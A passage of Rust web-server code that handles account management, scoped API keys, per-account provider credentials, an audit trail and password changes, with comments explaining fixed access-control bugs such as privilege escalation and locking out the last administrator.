) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string())));
    };
    let Some(principal) = resolve_any_credential(&state, &headers, attached.as_ref().map(|e| &e.0)) else {
        return Err(ApiError::from((StatusCode::UNAUTHORIZED,
            "Sign in to manage your API keys.".to_string())));
    };
    let account_id = principal.account_id().unwrap_or_default().to_string();
    let keys = db
        .list_api_keys(&account_id)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let public: Vec<_> = keys.iter().map(|k| k.to_public()).collect();
    Ok(Json(serde_json::json!({ "keys": public })))
}

/// Resolve the principal from a bearer presented as either a login session OR a
/// scoped API key.
///
/// The key handlers used to look the credential up as a SESSION only, which made
/// an API key a leaf: it could never mint another key, so the scope cap below was
/// dead code that no test could reach. Resolving both makes the cap real.
fn resolve_any_credential(
    state: &AppState,
    headers: &axum::http::HeaderMap,
    attached: Option<&crate::accounts::Principal>,
) -> Option<crate::accounts::Principal> {
    // The middleware's answer first: it resolved the same credential against the
    // same database AND the peer address. Re-resolving here is how a caller the
    // middleware identified as LocalTrusted (loopback, no credential presented)
    // came back as "no credential at all" and got a 401 telling them to sign in.
    if let Some(principal) = attached {
        return Some(principal.clone());
    }
    let tok = session_token_from_headers(headers)?;
    let db = state.db.as_ref()?;
    if let Ok(Some(acct)) = db.find_account_by_session_token(&tok) {
        return Some(crate::accounts::Principal::Account {
            account_id: acct.id,
            username: acct.username,
            role: acct.role,
            server_scope: acct.server_scope,
        });
    }
    if let Ok(Some((acct, scopes, key_name))) = db.find_account_by_api_key(&tok) {
        return Some(crate::accounts::Principal::ApiKey {
            account_id: acct.id,
            username: acct.username,
            role: acct.role,
            scopes,
            key_name,
            server_scope: acct.server_scope,
        });
    }
    None
}

#[derive(Deserialize)]
pub struct CreateApiKeyRequest {
    pub name: String,
    #[serde(default)]
    pub capabilities: Vec<String>,
    /// Optional TTL in seconds. Absent means "does not expire".
    pub expires_in_secs: Option<i64>,
}

/// `POST /api/auth/keys` - mint a scoped API key.
///
/// The key's scope is capped to the caller's own: a caller cannot ask for a key
/// broader than the account that is asking. That is what stops "create a key
/// with everything" from being a privilege-escalation route.
pub async fn create_api_key(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Json(payload): Json<CreateApiKeyRequest>,
) -> Result<Response, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string())));
    };
    let Some(principal) = resolve_any_credential(&state, &headers, attached.as_ref().map(|e| &e.0)) else {
        return Err(ApiError::from((StatusCode::UNAUTHORIZED,
            "Sign in to create an API key.".to_string())));
    };
    let name = payload.name.trim().to_string();
    if name.is_empty() || name.chars().count() > 64 {
        return Err(ApiError::from((StatusCode::BAD_REQUEST,
            "A key name must be 1-64 characters.".to_string())));
    }
    // Parse the requested scopes, rejecting anything the account does not hold
    // rather than silently dropping it: a key that quietly lost a capability
    // would be reported as scoped to something it is not.
    let mut scopes: Vec<crate::accounts::Capability> = Vec::new();
    for raw in &payload.capabilities {
        let wanted = crate::accounts::Capability::all()
            .iter()
            .copied()
            .find(|c| c.as_str() == raw.trim());
        let Some(cap) = wanted else {
            return Err(ApiError::from((StatusCode::BAD_REQUEST, format!(
                "[{}] is not a capability. Choose from: {}.",
                raw.trim(),
                crate::accounts::Capability::all().iter().map(|c| c.as_str()).collect::<Vec<_>>().join(", ")
            ))));
        };
        // BOTH bounds apply: the caller must hold the capability now (an
        // account through its role, an API key through its own scopes), and it
        // may not delegate more than it has. 
        if !principal.can(cap) {
            return Err(ApiError::from((StatusCode::FORBIDDEN, format!(
                "You do not hold [{}], so you cannot delegate it to a key.",
                cap.as_str()
            ))));
        }
        if !scopes.contains(&cap) {
            scopes.push(cap);
        }
    }
    if scopes.is_empty() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST,
            "A key must hold at least one capability.".to_string())));
    }
    let ttl = payload.expires_in_secs.filter(|s| *s > 0);
    // A key belongs to an account; without one it could never authenticate
    // (`find_account_by_api_key` joins the owner), so minting it would hand the
    // caller a dead credential and store an orphan row. LocalTrusted on a
    // no-account install reaches here with no account id.
    let Some(owner_id) = principal.account_id() else {
        return Err(ApiError::from((StatusCode::BAD_REQUEST,
            "API keys belong to an account, and this install has none. Create an account first."
                .to_string())));
    };
    let (record, raw_key) = db
        .create_api_key(owner_id, &name, &scopes, ttl)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    audit(&state, &principal.label(), "api_key_created", &record.name,
        &format!("scopes={}", scopes.iter().map(|c| c.as_str()).collect::<Vec<_>>().join(",")));
    let mut resp = Json(serde_json::json!({
        "key": raw_key,          // shown ONCE - only a digest is stored
        "record": record.to_public(),
    }))
    .into_response();
    resp.headers_mut().insert(
        "cache-control",
        axum::http::HeaderValue::from_static("no-store"),
    );
    Ok(resp)
}

/// `POST /api/auth/keys/:id/revoke` - revoke one of the caller's own keys.
pub async fn revoke_api_key(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string())));
    };
    let Some(principal) = resolve_any_credential(&state, &headers, attached.as_ref().map(|e| &e.0)) else {
        return Err(ApiError::from((StatusCode::UNAUTHORIZED,
            "Sign in to revoke your API keys.".to_string())));
    };
    let account_id = principal.account_id().unwrap_or_default().to_string();
    // The account scope is enforced in the WHERE clause, so one account cannot
    // revoke another's key by guessing an id.
    let revoked = db
        .revoke_api_key(&id, &account_id)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    if revoked {
        audit(&state, &principal.label(), "api_key_revoked", &id, "");
        Ok(Json(serde_json::json!({ "status": "revoked" })))
    } else {
        Err(ApiError::from((StatusCode::NOT_FOUND,
            "No such key, or it was already revoked.".to_string())))
    }
}

/// `GET /api/audit` - the recent audit trail (admin only).
///
/// Before this, a privileged change left no trace: `POST /api/accounts/:id`
/// returned `{"status":"updated"}` and the question "why can this account run
/// bash now?" was unanswerable after the fact (round-25 feature gap, wave 28).
pub async fn list_audit(
    State(state): State<AppState>,
    Query(query): Query<AuditQuery>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE,
            "No account database.".to_string())));
    };
    let entries = db
        .list_audit(query.limit.unwrap_or(100), query.action.as_deref())
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    Ok(Json(serde_json::json!({
        "entries": entries,
        "cap": crate::accounts::AUDIT_LOG_CAP,
    })))
}

#[derive(Deserialize)]
pub struct AuditQuery {
    pub limit: Option<usize>,
    pub action: Option<String>,
}

/// `GET /api/accounts` - every account (admin only).
pub async fn list_accounts(State(state): State<AppState>) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE, "No account database.".to_string())));
    };
    let accounts = db.list_accounts().map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    Ok(Json(serde_json::json!({ "accounts": accounts.iter().map(account_json).collect::<Vec<_>>() })))
}

#[derive(Deserialize)]
pub struct CreateAccountRequest {
    pub username: String,
    pub password: String,
    pub role: Option<String>,
}

// ---------------------------------------------------------------------------
// A provider that belongs to ONE account
// ---------------------------------------------------------------------------

/// `GET /api/accounts/:id/provider` - does this account have its own provider?
///
/// **No key field at all**, and that is the whole point. The install-wide
/// `GET /api/config` answers `api_key` as the redaction marker, and a
/// read-modify-write round trip of that shape stored the redacted string back
/// as the credential - which cost an hour of live verification and ended in a
/// confusing 401 on every later turn. A redacted value is a value: to a client
/// that round-trips it, it is indistinguishable from a real one. So there is
/// nothing here for a client to send back, and `POST` therefore requires a
/// fresh key every time.
#[derive(Deserialize)]
pub struct SetAccountProviderRequest {
    pub api_base: String,
    pub api_key: String,
    pub model: String,
}

/// `GET /api/accounts/:id/provider`.
pub async fn get_account_provider(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE, "No account database.".to_string())));
    };
    // A provider for an account that does not exist is a 404, not an empty
    // answer: a caller who cannot tell the two apart cannot audit either, and
    // "no provider" reads as a perfectly normal state that simply has no row.
    db.list_accounts()
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?
        .iter()
        .find(|a| a.id == id)
        .ok_or_else(|| ApiError::from((StatusCode::NOT_FOUND, "No such account.".to_string())))?;

    let summary = db
        .get_account_provider(&id)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let (has_provider, api_base, model, created_at, updated_at) = match summary {
        Some(s) => (true, s.api_base, s.model, s.created_at, s.updated_at),
        None => (false, String::new(), String::new(), String::new(), String::new()),
    };
    // Written out by hand rather than derived, exactly like `account_json`:
    // one added field is a leak, and the field that must never be added here
    // is the key.
    Ok(Json(serde_json::json!({
        "has_provider": has_provider,
        "account_id": id,
        "api_base": api_base,
        "model": model,
        "created_at": created_at,
        "updated_at": updated_at,
    })))
}

/// `POST /api/accounts/:id/provider` - set (or replace) the account's provider.
///
/// The key is ALWAYS required and ALWAYS fresh. There is no read-modify-write
/// round trip to protect against here, because `GET` never returns a key to
/// send back: a caller who wants to change only the model re-sends the key.
/// A body whose key is the redaction marker is refused BY NAME, so the caller
/// learns what they did rather than getting a 401 three turns later.
pub async fn set_account_provider(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<SetAccountProviderRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE, "No account database.".to_string())));
    };
    let accounts = db
        .list_accounts()
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let target = accounts
        .iter()
        .find(|a| a.id == id)
        .ok_or_else(|| ApiError::from((StatusCode::NOT_FOUND, "No such account.".to_string())))?;

    crate::config::validate_account_provider_input(&payload.api_base, &payload.api_key, &payload.model)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;

    db.set_account_provider(&id, &payload.api_base, &payload.api_key, &payload.model)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;

    // Naming the account, never the key: the audit trail records that a
    // credential was set, not what it was.
    audit(
        &state,
        &audit_actor(&state, &headers),
        "account_provider_set",
        &target.username,
        &format!("api_base={}, model={}", payload.api_base.trim(), payload.model.trim()),
    );
    Ok(Json(serde_json::json!({ "status": "set" })))
}

/// `DELETE /api/accounts/:id/provider` - clear it; the account falls back to the
/// install-wide provider.
pub async fn delete_account_provider(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE, "No account database.".to_string())));
    };
    let accounts = db
        .list_accounts()
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let target = accounts
        .iter()
        .find(|a| a.id == id)
        .ok_or_else(|| ApiError::from((StatusCode::NOT_FOUND, "No such account.".to_string())))?;

    let _ = db
        .delete_account_provider(&id)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    audit(
        &state,
        &audit_actor(&state, &headers),
        "account_provider_deleted",
        &target.username,
        "",
    );
    Ok(Json(serde_json::json!({ "status": "deleted" })))
}

/// `POST /api/accounts` - add an account (admin only).
pub async fn create_account(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<CreateAccountRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE, "No account database.".to_string())));
    };
    let username = crate::accounts::validate_username(&payload.username)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;
    crate::accounts::validate_password(&payload.password)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;
    let role = match payload.role.as_deref() {
        Some(r) => crate::accounts::AccountRole::parse(r).ok_or_else(|| {
            ApiError::from((StatusCode::BAD_REQUEST,
                "Role must be one of: admin, operator, viewer.".to_string()))
        })?,
        None => crate::accounts::AccountRole::Viewer,
    };
    let hash = crate::accounts::hash_password(&payload.password)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let account = db
        .create_account(&username, &hash, role)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;
    audit(&state, &audit_actor(&state, &headers), "account_created", &username,
        &format!("role={}", role.as_str()));
    Ok(Json(serde_json::json!({ "status": "created", "account": account_json(&account) })))
}

#[derive(Deserialize, Default)]
pub struct UpdateAccountRequest {
    pub role: Option<String>,
    pub disabled: Option<bool>,
    pub password: Option<String>,
}

/// `POST /api/accounts/:id` - re-role, disable/enable, or reset a password.
///
/// Disabling an account must kill its live sessions, and that is enforced in the
/// DB layer rather than here: a handler-level "also delete sessions" would be
/// one edit away from being forgotten.
///
/// THE LAST ADMINISTRATOR MAY NOT BE DEMOTED OR DISABLED. This was a real P1,
/// found by trying it: `delete_account` protected the last administrator, but
/// `POST /api/accounts/:id` did not, so an admin could demote themselves to
/// viewer - and after that no route was reachable to promote them back, because
/// the very capability they needed was the one they had just given away. The only
/// recovery was editing the SQLite file by hand. The rule here is "no change may
/// leave zero administrators", which covers demotion, disabling, and the caller
/// doing it to themselves.
pub async fn update_account(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<UpdateAccountRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE, "No account database.".to_string())));
    };
    let role = match payload.role.as_deref() {
        Some(r) => Some(crate::accounts::AccountRole::parse(r).ok_or_else(|| {
            ApiError::from((StatusCode::BAD_REQUEST,
                "Role must be one of: admin, operator, viewer.".to_string()))
        })?),
        None => None,
    };
    let hash = match payload.password.as_deref() {
        Some(p) if !p.trim().is_empty() => {
            crate::accounts::validate_password(p)
                .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;
            Some(crate::accounts::hash_password(p)
                .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?)
        }
        _ => None,
    };

    // Would this change remove the target from the set of usable administrators?
    // A demotion does (role changes), a disable does (a disabled admin cannot sign
    // in), and the DELETE route already refuses the last admin outright.
    //
    // The read and the write are ONE critical section. Two concurrent demotions
    // used to each list two admins, each conclude it may remove one, and leave
    // zero - the same unrecoverable state the last-admin rule exists to prevent,
    // reached by doing the check correctly twice. `delete_account` takes the
    // same lock for the same reason.
    let _guard = lock_admin_mutations();
    let removes_an_admin = role.is_some_and(|r| r != crate::accounts::AccountRole::Admin)
        || payload.disabled == Some(true);
    if removes_an_admin {
        let accounts = db
            .list_accounts()
            .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
        let target_is_admin = accounts
            .iter()
            .find(|a| a.id == id)
            .is_some_and(|a| matches!(a.role, crate::accounts::AccountRole::Admin) && !a.disabled);
        if target_is_admin {
            let live_admins = accounts
                .iter()
                .filter(|a| matches!(a.role, crate::accounts::AccountRole::Admin) && !a.disabled)
                .count();
            if live_admins <= 1 {
                return Err(ApiError::from((StatusCode::CONFLICT,
                    "This is the last administrator. Promote another account to admin first - \
                     otherwise nobody could administer this installation."
                        .to_string())));
            }
        }
    }

    db.update_account(&id, role, payload.disabled, hash.as_deref())
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let mut what: Vec<String> = Vec::new();
    if payload.role.is_some() { what.push(format!("role={}", 
        payload.role.as_deref().unwrap_or(""))); }
    if payload.disabled.is_some() { what.push(format!("disabled={}", payload.disabled.unwrap())); }
    if payload.password.is_some() { what.push("password_reset".to_string()); }
    audit(&state, &audit_actor(&state, &headers), "account_updated", &id, &what.join(", "));
    Ok(Json(serde_json::json!({ "status": "updated" })))
}

/// `DELETE /api/accounts/:id` - remove an account and its sessions.
///
/// The last remaining admin may not delete itself. Locking the only
/// administrator out of their own install is unrecoverable without shell access
/// to the database file, which is not a state a user should ever reach by
/// clicking a button.
pub async fn delete_account(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE, "No account database.".to_string())));
    };
    // Same read-then-write as `update_account`: the count that permits the
    // delete and the delete itself are one critical section, so two concurrent
    // removals cannot each be told the other admin is still there.
    let _guard = lock_admin_mutations();
    let accounts = db.list_accounts().map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let target = accounts.iter().find(|a| a.id == id);
    let Some(target) = target else {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "No such account.".to_string())));
    };
    if matches!(target.role, crate::accounts::AccountRole::Admin) {
        let admins = accounts
            .iter()
            .filter(|a| matches!(a.role, crate::accounts::AccountRole::Admin) && !a.disabled)
            .count();
        if admins <= 1 {
            return Err(ApiError::from((StatusCode::CONFLICT,
                "This is the last administrator. Promote another account to admin first - \
                 otherwise nobody could administer this installation."
                    .to_string())));
        }
    }
    let self_id = current_principal(&state, &headers, attached.as_ref().map(|e| &e.0))
        .account_id()
        .map(str::to_string);
    if self_id.as_deref() == Some(id.as_str()) {
        return Err(ApiError::from((StatusCode::CONFLICT,
            "You cannot delete the account you are signed in as.".to_string())));
    }
    db.delete_account(&id).map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    audit(&state, &audit_actor(&state, &headers), "account_deleted", &target.username, "");
    Ok(Json(serde_json::json!({ "status": "deleted" })))
}

// --- helpers shared by the account handlers --------------------------------

/// `POST /api/auth/password` - change the SIGNED-IN account's own password.
///
/// This was the most obvious hole in the account system: an admin could reset
/// anyone's password, but a user could not change their own. That matters because
/// the admin reset path revokes every session (round-24 P2-2), so the only way a
/// user could rotate a compromised password themselves was to ask an
/// administrator to do it and be signed out everywhere as a result.
///
/// The current password is required, so a stolen session token alone cannot
/// rotate the credential and lock the real owner out. After the change every
/// OTHER session is dropped (the same revocation the admin path performs) and the
/// caller is handed a fresh one, so they are not forced to log in again.
pub async fn change_own_password(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<ChangePasswordRequest>,
) -> Result<Response, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string())));
    };
    let Some(tok) = session_token_from_headers(&headers) else {
        return Err(ApiError::from((StatusCode::UNAUTHORIZED,
            "Sign in to change your password.".to_string())));
    };
    let Some(account) = db.find_account_by_session_token(&tok).ok().flatten() else {
        return Err(ApiError::from((StatusCode::UNAUTHORIZED,
            "Sign in to change your password.".to_string())));
    };
    let Some(stored_hash) = db.find_account_by_username(&account.username).ok().flatten().map(|(_, h)| h) else {
        return Err(ApiError::from((StatusCode::UNAUTHORIZED,
            "Could not verify the current password.".to_string())));
    };
    if !crate::accounts::verify_password(&payload.current_password, &stored_hash) {
        return Err(ApiError::from((StatusCode::UNAUTHORIZED,
            "The current password is not correct.".to_string())));
    }
    crate::accounts::validate_password(&payload.new_password)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;

    // Revokes every session this account owns - the caller's included - which is
    // exactly what a password rotation must do.
    db.update_account(&account.id, None, None, Some(&crate::accounts::hash_password(&payload.new_password).map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?))
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;

    // Re-issue for the caller so a self-service password change does not log
    // them out of the tab they just used.
    let token = crate::accounts::generate_session_token();
    let digest = crate::accounts::session_token_digest(&token);
    db.create_session(&account.id, &digest, crate::accounts::SESSION_TTL_SECS)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let _ = db.touch_account_login(&account.id);

    let mut resp = Json(serde_json::json!({
        "status": "changed",
        "token": token,
        "note": "Your password has been changed. Every other session has been signed out.",
    }))
    .into_response();
    let cookie = format!(
        "harness_session={}; HttpOnly; SameSite=Strict; Path=/; Max-Age={}",
        token,
        crate::accounts::SESSION_TTL_SECS
    );
    if let Ok(value) = axum::http::HeaderValue::from_str(&cookie) {
        resp.headers_mut().insert(axum::http::header::SET_COOKIE, value);
    }
    Ok(resp)
}

#[derive(Deserialize)]
pub struct ChangePasswordRequest {
    pub current_password: String,
    pub new_password: String,
}

fn account_count(state: &AppState) -> usize {
    state.db.as_ref().map(|d| d.count_accounts().unwrap_or(0)).unwrap_or(0)
}

/// The ONE process-wide lock around administrator-account mutations.
///
/// Three handlers decide from a COUNT and then write: `update_account` and
/// `delete_account` may leave the install with zero admins when two demotions
/// each see the other admin still present, and `auth_setup` may create two
/// "first" admins when two bootstraps each see an empty table. The database
/// calls are synchronous, so this is a std mutex held across no await - the
/// whole decision and its write happen under it, one at a time.
///
/// Process-wide is the guarantee this file can make: every HTTP request in an
/// install goes through this process. A second process opening the same
/// database would need the decision in SQL (a conditional insert, a guarded
/// update), which is the DB layer's to provide; the handler lock is what makes
/// the API itself unable to reach the bad state.
fn admin_mutations() -> &'static Mutex<()> {
    static LOCK: OnceLock<Mutex<()>> = OnceLock::new();
    LOCK.get_or_init(|| Mutex::new(()))
}

fn lock_admin_mutations() -> std::sync::MutexGuard<'static, ()> {
    // A panic elsewhere must not wedge account administration forever; the
    // guarded section only reads and writes rows, so the state is still sound.
    admin_mutations().lock().unwrap_or_else(|e| e.into_inner())
}

/// Who is acting, for the audit trail.
///
/// The principal's LABEL, not its id: an audit row must still read after the
/// account it describes has been deleted, which is exactly when the trail is most
/// likely to be wanted. Best-effort by design - a failure to identify the actor
/// must not undo the action being audited - so it falls back to `local`.
///
/// DELIBERATELY header-only, and NOT taking the principal the middleware
/// attached. One of its callers is `redeem_reference_token`, which lives on
/// `/api/auth/reference` - a PUBLIC route, gated at `None`, so no middleware
/// principal exists for it and the headers are the only honest source there.
/// Threading an `Option<&Principal>` through every audit call would give eleven
/// handlers a parameter used once each for a LABEL, which is a much larger diff
/// than the defect it fixes is worth. The gap it leaves is named rather than
/// hidden: a loopback caller that presents nothing is recorded as `anonymous`
/// rather than `local`. It moves no capability decision anywhere - it is a label
/// on a row, and it is asserted by this comment.
fn audit_actor(state: &AppState, headers: &axum::http::HeaderMap) -> String {
    current_principal(state, headers, None).label()
}

/// Write one audit row, best-effort.
///
/// The audit write is deliberately outside the action's own transaction: a
/// failure to record must not roll back the change being recorded, and recording
/// must not be able to fail the user's request.
fn audit(state: &AppState, actor: &str, action: &str, target: &str, detail: &str) {
    if let Some(db) = state.db.as_ref() {
        let _ = db.append_audit(actor, action, target, detail);
    }
}

/// A readable description of what a permission save changed.
///
/// The mode and the four group policies plus the per-tool rules are the whole
/// policy; the audit row says which of them moved rather than dumping a JSON
/// blob nobody reads a week later. Bounded, so a save with hundreds of rules
/// cannot produce an unbounded row.
fn collect_permission_changes(
    rules_applied: &[(String, String)],
    effective: &(
        String,
        String,
        String,
        String,
        String,
        std::collections::HashMap<String, crate::config::PermissionLevel>,
    ),
) -> String {
    let mut parts: Vec<String> = Vec::new();
    for (tool, level) in rules_applied {
        parts.push(format!("{tool}={level}"));
    }
    if parts.len() > 32 {
        parts.truncate(32);
        parts.push("...".to_string());
    }
    let mode = effective.0.clone();
    let mut out = format!("mode={mode}");
    if !parts.is_empty() {
        out.push_str(&format!(" rules=[{}]", parts.join(", ")));
    }
    out
}

/// The account shape the API returns. Always explicitly free of the hash: a
/// single added field here would be a leak, so the shape is written out rather
/// than derived from the record.
fn account_json(a: &crate::accounts::AccountRecord) -> serde_json::Value {
    serde_json::json!({
        "id": a.id,
        "username": a.username,
        "role": a.role.as_str(),
        "disabled": a.disabled,
        // Which servers this account may reach. Empty = every server. A client
        // has to be able to read this: a redemption response that does not show
        // the scope it granted is an account whose reach the caller cannot see.
        "server_scope": a.server_scope,
        "created_at": a.created_at,
        "updated_at": a.updated_at,
        "last_login_at": a.last_login_at,
    })
}

/// Pull the presented session token from the request headers.
///
/// The same extraction the middleware uses, duplicated here because a handler
/// runs after the middleware has already consumed the request body - and because
/// `Principal` is not reliably in the extensions of every path a handler serves.
fn session_token_from_headers(headers: &axum::http::HeaderMap) -> Option<String> {
    if let Some(v) = headers
        .get(axum::http::header::AUTHORIZATION)
        .and_then(|h| h.to_str().ok())
    {
        if let Some(tok) = v.strip_prefix("Bearer ").or_else(|| v.strip_prefix("bearer ")) {
            return Some(tok.trim().to_string());
        }
    }
    // The login-session cookie. This is the path an `EventSource` takes: it
    // cannot send a header, and putting the token in the query string put it in
    // every access log (round-24 red team P3-1). The browser attaches this cookie
    // to same-origin requests by itself, `EventSource` included.
    if let Some(v) = headers
        .get(axum::http::header::COOKIE)
        .and_then(|h| h.to_str().ok())
    {
        for pair in v.split(';') {
            if let Some(tok) = pair.trim().strip_prefix("harness_session=") {
                let tok = tok.trim();
                if !tok.is_empty() {
                    return Some(tok.to_string());
                }
            }
        }
    }
    headers
        .get("x-harness-token")
        .and_then(|h| h.to_str().ok())
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
}

/// Resolve the principal from the request, with no database lookup when the
/// account system is off.
///
/// `attached` is the principal the SECURITY MIDDLEWARE already resolved and put
/// in the request's extensions, and it is preferred whenever it is there. This
/// function used to resolve from headers alone, which was a SECOND OPINION on
/// the same question - the exact thing the middleware's own comment says it fixed
/// - and the two disagreed for one caller: a loopback client that presents
/// nothing. `security_middleware` answers `LocalTrusted` for it (access rule
/// step 3: no credential, peer is loopback), while a header-only re-resolution
/// answers `Anonymous`, which holds NO capability at all. A request the
/// middleware had authorised as the operator at their own machine therefore
/// arrived at `GET /api/auth/reference-tokens` as a 403 "manage_accounts
/// required". The web UI never saw it because it always carries a session
/// cookie; only a credential-less client - the tray's admin console - did, and
/// its whole Invitations area was dead behind a 403 that named the wrong fix.
///
/// The header path stays as the fallback for a router built without the
/// middleware, which is what every in-process test in this file is.
fn current_principal(
    state: &AppState,
    headers: &axum::http::HeaderMap,
    attached: Option<&crate::accounts::Principal>,
) -> crate::accounts::Principal {
    if let Some(principal) = attached {
        return principal.clone();
    }
    let count = account_count(state);
    if count == 0 {
        return crate::accounts::Principal::LocalTrusted;
    }
    let Some(tok) = session_token_from_headers(headers) else {
        return crate::accounts::Principal::Anonymous;
    };
    let Some(db) = state.db.as_ref() else {
        return crate::accounts::Principal::LocalTrusted;
    };
    match db.find_account_by_session_token(&tok) {
        Ok(Some(acct)) if !acct.disabled => crate::accounts::Principal::Account {
            account_id: acct.id,
            username: acct.username,
            role: acct.role,
            server_scope: acct.server_scope,
        },
        _ => crate::accounts::Principal::Anonymous,
    }
}

/// Refuse a request that selects a server the caller's account cannot use.
///
/// The decision is `crate::web::security::server_scope_denial`, the same one the
/// middleware applies to the routes whose path names a server - so a body-borne
/// `server_id` and a path-borne one answer identically. An empty scope is every
/// server, which is the pre-column behaviour and stays allowed.
fn require_server_scope(
    principal: &crate::accounts::Principal,
    server_id: &str,
) -> Result<(), ApiError> {
    match crate::web::security::server_scope_denial(principal, server_id) {
        Some(denial) => Err(ApiError::from((StatusCode::FORBIDDEN, denial))),
        None => Ok(()),
    }
}

/// The id this execution server answers to: its configured identity, or the
/// built-in `local` when it has none. The same answer `server_info` gives.
async fn this_server_id(state: &AppState) -> String {
    let conf = state.config.read().await;
    if conf.server_identity.trim().is_empty() {
        "local".to_string()
    } else {
        conf.server_identity.trim().to_string()
    }
}

// ============================================================================
// Automations (first-class scheduled agent runs)
// ============================================================================

/// `POST /api/automations` - create or update an automation.
/// Lowercase alphanumeric slug used for automation ids.
fn slugify_automation_name(name: &str) -> String {
    name.to_lowercase()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
        .collect::<String>()
        .trim_matches('-')
        .to_string()
}

/// Pick the id a save will use when the caller did not name one.
///
/// Readable (a slug of the name) AND unique: two automations whose names
/// slugify the same ("Dup"/"DUP") used to share an id, so the second save
/// silently replaced the first. The uniqueness pass used to live in a block
/// that could never run - the slug was assigned before it - so this one
/// function is the whole rule.
fn unique_automation_id<'a>(name: &str, existing: impl IntoIterator<Item = &'a str>) -> String {
    let slug = slugify_automation_name(name);
    let base = if slug.is_empty() {
        format!("auto-{}", chrono::Utc::now().timestamp_millis())
    } else {
        format!("auto-{slug}")
    };
    let taken: std::collections::HashSet<&str> = existing.into_iter().collect();
    if !taken.contains(base.as_str()) {
        return base;
    }
    for n in 2..=999 {
        let candidate = format!("{base}-{n}");
        if !taken.contains(candidate.as_str()) {
            return candidate;
        }
    }
